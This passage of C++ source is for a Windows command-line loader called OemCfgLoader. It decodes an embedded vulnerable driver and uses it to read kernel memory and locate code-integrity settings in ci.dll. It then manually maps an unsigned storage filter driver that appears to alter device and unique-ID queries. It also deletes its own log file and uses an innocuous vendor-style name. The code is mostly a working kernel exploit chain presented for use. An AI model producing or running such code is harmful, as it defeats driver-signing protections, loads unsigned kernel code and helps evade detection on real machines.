    HANDLE h = CreateFileW(kFilterCtlPath, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                           nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE || !h) return false;
    CloseHandle(h);
    return true;
}

static bool GetFilterStats(OEMCFG_STATS* out) {
    HANDLE h = CreateFileW(kFilterCtlPath, GENERIC_READ | GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE,
                           nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE || !h) return false;
    OEMCFG_STATS st{};
    DWORD ret = 0;
    BOOL ok = DeviceIoControl(h, OEMCFG_IOCTL_STATS, nullptr, 0, &st, sizeof(st), &ret, nullptr);
    CloseHandle(h);
    if (!ok) return false;
    if (out) *out = st;
    return true;
}

static bool LoadFilter(const std::wstring& /*driverPath*/, const std::wstring& seed, std::wstring* err) {
    if (!EnablePrivilege(SE_DEBUG_NAME) || !EnablePrivilege(SE_LOAD_DRIVER_NAME)) {
        *err = L"failed to enable driver load privileges";
        return false;
    }
    if (FilterCtlAnswers()) {
        *err = L"OemCfgFilter module is already loaded in this boot (reboot required to reload)";
        return false;
    }
    DeleteRegTree(HKEY_LOCAL_MACHINE, kOldFilterRegPath);
    DeleteRegTree(HKEY_LOCAL_MACHINE, kSeedRegPath);
    if (!RegSetString(HKEY_LOCAL_MACHINE, kSeedRegPath, L"Seed", seed)) {
        *err = L"failed to write filter seed";
        return false;
    }
    std::vector<uint8_t> filterImage;
    if (!DecodeBlob(kEmbeddedFilter, kEmbeddedFilterSize, filterImage)) {
        *err = L"embedded filter image missing";
        return false;
    }
    uint64_t mappedBase = 0;
    if (!MapFilterDriver(filterImage, err, &mappedBase)) return false;
    if (!FilterCtlAnswers()) {
        *err = L"filter mapped but control device did not answer";
        return false;
    }
    wprintf(L"manual_map=True mapped_base=0x%llX\n", (unsigned long long)mappedBase);
    return true;
}

static bool UnloadFilter(bool removeService) {
    // Never detach/delete live storage-stack filter devices: volume/partmgr and
    // cached handles may still reference them, which corrupts filesystem I/O
    // and can kill critical processes (csrss 0xEF). The filter stays attached
    // until reboot; this command only marks/cleans the service registration.
    if (removeService) {
        DeleteRegTree(HKEY_LOCAL_MACHINE, kOldFilterRegPath);
        DeleteRegTree(HKEY_LOCAL_MACHINE, kSeedRegPath);
    }
    return true;
}

static void PrintUsage() {
    wprintf(L"usage: OemCfgLoader.exe probe <vuln.sys>\n");
    wprintf(L"       OemCfgLoader.exe load [seed]\n");
    wprintf(L"       OemCfgLoader.exe status | unload | remove\n");
}

int wmain(int argc, wchar_t** argv) {
    InitNtdll();
    DeleteFileW(L"C:\\ProgramData\\OemCfg\\loader.log");
    if (argc < 2) { PrintUsage(); return 2; }
    std::wstring cmd = argv[1];

    if (cmd == L"status") {
        OEMCFG_STATS st{};
        bool have = GetFilterStats(&st);
        bool attached = have && st.attached_count > 0;
        wprintf(L"driver_loaded=%ls module_loaded=%ls attached=%u\n",
                attached ? L"True" : L"False", have ? L"True" : L"False",
                have ? st.attached_count : 0u);
        return attached ? 0 : 1;
    }
    if (cmd == L"stats") {
        OEMCFG_STATS st{};
        if (!GetFilterStats(&st)) {
            wprintf(L"driver_loaded=False\n");
            return 1;
        }
        wprintf(L"driver_loaded=%ls total=%u storage_query=%u device_prop=%u unique_id=%u device_id=%u protocol=%u patch_requests=%u patch_completed=%u code_count=%u codes=",
                st.attached_count ? L"True" : L"False",
                st.total_dev_control, st.storage_query, st.prop_device, st.prop_unique_id,
                st.prop_device_id, st.prop_protocol, st.patch_requests, st.patch_completed, st.code_count);
        for (int i = 0; i < 8; ++i) wprintf(L"%s0x%X", i ? L"," : L"", st.last_codes[i]);
        wprintf(L" attached=%u detached=%u\n", st.attached_count, st.detached);
        return st.attached_count > 0 ? 0 : 1;
    }
    if (cmd == L"unload" || cmd == L"remove") {
        bool ok = UnloadFilter(cmd == L"remove");
        OEMCFG_STATS st{};
        bool have = GetFilterStats(&st);
        bool attached = have && st.attached_count > 0;
        wprintf(L"driver_loaded=%ls module_loaded=%ls\n", attached ? L"True" : L"False", have ? L"True" : L"False");
        wprintf(L"unload_ok=%ls restart_required_to_unload_module=%ls\n", ok ? L"True" : L"False", have ? L"True" : L"False");
        return ok ? 0 : 1;
    }
    if (cmd != L"load" && argc < 3) { PrintUsage(); return 2; }

    std::wstring err;
    std::vector<uint8_t> vulnImage;
    if (!DecodeBlob(kEmbeddedVuln, kEmbeddedVulnSize, vulnImage)) {
        wprintf(L"error: embedded vulnerable driver missing\n");
        return 1;
    }
    if (!LoadVulnDriver(vulnImage, &err)) {
        wprintf(L"error: %ls\n", err.c_str());
        return 1;
    }
    if (cmd == L"probe") {
        CI_OPTIONS_INFO ci;
        bool found = FindCiOptions(&ci);
        uint64_t ciBase = GetModuleBase(L"ci.dll");
        RTL_OSVERSIONINFOW osvi{};
        osvi.dwOSVersionInfoSize = sizeof(osvi);
        if (g_RtlGetVersion) g_RtlGetVersion(&osvi);
        wprintf(L"build=%lu ci_base_found=%ls\n", osvi.dwBuildNumber, ciBase ? L"True" : L"False");
        if (found) {
            wprintf(L"cipolicy_rva=0x%X vsize=0x%X ci_options_offset=0x%X value=0x%X\n",
                    ci.sec.rva, ci.sec.vsize, ci.offset, ci.value);
        } else {
            CI_SECTION_INFO sec;
            if (ciBase && ParseCiPolicySection(ciBase, &sec)) {
                wprintf(L"cipolicy_rva=0x%X vsize=0x%X raw=0x%X\n", sec.rva, sec.vsize, sec.rawsize);
                for (uint32_t off : {0u, 4u, 8u, 12u, 16u}) {
                    uint32_t v = 0;
                    if (ReadKernel(ciBase + sec.rva + off, &v, 4)) wprintf(L"  +0x%X=0x%X\n", off, v);
                }
            } else {
                wprintf(L"cipolicy_section=False\n");
            }
        }
        UnloadVulnDriver();
        return found ? 0 : 1;
    }
    if (cmd == L"load") {
        std::wstring seed = L"oemcfg-default";
        if (argc >= 3) seed = argv[2];
        bool ok = LoadFilter(L"", seed, &err);
        UnloadVulnDriver();
        if (!ok) {
            wprintf(L"error: %ls\n", err.c_str());
            return 1;
        }
        wprintf(L"driver_loaded=True\n");
        return 0;
    }
    UnloadVulnDriver();
    PrintUsage();
    return 2;
}
